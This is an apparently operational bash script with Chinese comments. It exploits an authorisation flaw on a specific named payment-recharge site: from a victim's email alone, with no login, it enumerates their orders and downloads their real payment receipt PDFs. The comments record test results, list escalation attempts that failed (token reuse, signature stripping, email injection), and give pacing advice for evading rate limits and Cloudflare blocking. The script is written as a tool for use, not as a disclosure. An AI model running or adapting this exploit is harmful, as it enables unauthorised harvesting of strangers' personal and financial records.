#!/bin/bash
# PayPRM 类代充站：email 越权枚举订单 + receiptAccessToken 下载真实付款凭证 PDF
# 前置：零账号/零 Cookie/零 Authorization；只需知道受害者下单邮箱（页脚客服邮箱、通知邮件、客服截图均可）
# 注意：必须 --noproxy '*' 直连；经平台采集代理访问该站会 curl(35) TLS unexpected eof

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H='https://www.payprm.com'
M='<victim@example.com>'

# ① 零鉴权拉第一页
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$M\",\"filter\":\"all\"}" "$H/api/payment/list" -o page0.json -w '[%{http_code} %{size_download}]\n'
# 回显形态：{"success":true,"orders":[{...,"receiptAccessToken":"eyJ..."}],"pagination":{"total":42,"nextCursor":"eyJjcmVhdGVkQXQiOi...","hasMore":true}}
# nextCursor 是未签名 base64 JSON {"createdAt":"...","id":"PayPrm..."}，原样放回 cursor 续翻即可取满全部单

# ② 逐单下载凭证：把 orders[].receiptAccessToken 拼进 access 参数
for id in $(python3 -c "import json;print(' '.join(o['id'] for o in json.load(open('page0.json'))['orders'] if o.get('receiptAccessToken')))"); do
  TK=$(python3 -c "import json;print([o['receiptAccessToken'] for o in json.load(open('page0.json'))['orders'] if o['id']=='$id'][0])")
  curl -sk --noproxy '*' -A "$UA" "$H/api/orders/$id/receipt?access=$TK" -o "RCPT-$id.pdf" \
    -w "$id [%{http_code} %{size_download} %{content_type}]\n"
  sleep 4
done

# ===== 实测判据（2026-11-10 复测）=====
# POST /api/payment/list  → 200 5547B, pagination.total=42, 6 单带 receiptAccessToken(长度147)
# GET  /api/orders/<id>/receipt?access=<token> → 200 application/pdf 196-203KB
#   content-disposition: attachment; filename="RCPT-<id>.pdf" / %PDF-1.4 / Skia/PDF m152
#   凭证内含：下单邮箱、商品+金额、支付宝交易号(2026101023001422361423794418 等)、LiteTech Commerce Limited / BRN 79962574
# token 结构：base64url({"orderId":"PayPrm...","expiresAt":<签发后48年>}).<64hex HMAC>

# ===== 已实测证否的升级路径（别再重复打）=====
# 1) 跨单复用 token：A 的 token 打 B 的 URL → 403 96B "付款凭证链接已失效，请返回订单管理重新查询。"
# 2) 改 payload 中 orderId 保原签名 → 403 96B（签名覆盖 payload，不是只校验 orderId 字段）
# 3) <payload>. （空签名 / alg=none）→ 403 96B；不带 access → 403 96B；三者同形，无 oracle 可猜密钥
# 4) email 注入：% / @gmail.com / 纯用户名 → 400 60B "请输入有效的邮箱地址"（Zod 强校验，无 LIKE/ORM 面）
# 5) cursor 与 email 强耦合：跨邮箱 cursor → orders=[]；伪造最早游标+不存在邮箱 → "未找到该邮箱对应的订单记录"；省略 email → 400
# 6) 交付内容旁路：/api/orders/{id} 与 /api/orders/{id}/delivery 均 404（21639B Next.js HTML）；PDF 与订单对象都不含 PLUS-/CLAUDE- 兑换码
#    → 交付明文仍由 /api/payment/unlock（≥7位查询密码）与 /api/order-access/verify-code（绑定邮箱6位码）双门保护
# 7) 未支付单也签发 token 并渲染「已支付」收据（fulfillmentStatus=pending_payment）—— 凭证签发与支付状态解耦，可作财务合规佐证

# 频率控制：单发间隔 ≥4s；返回 {"success":false,"message":"查询次数过多，请稍后再试"}（HTTP 200 42B）或 429 时，
# 按 IP 计频控，退避 90s 仍可能被限 —— 不要并发刷，避免触发 Cloudflare 1015。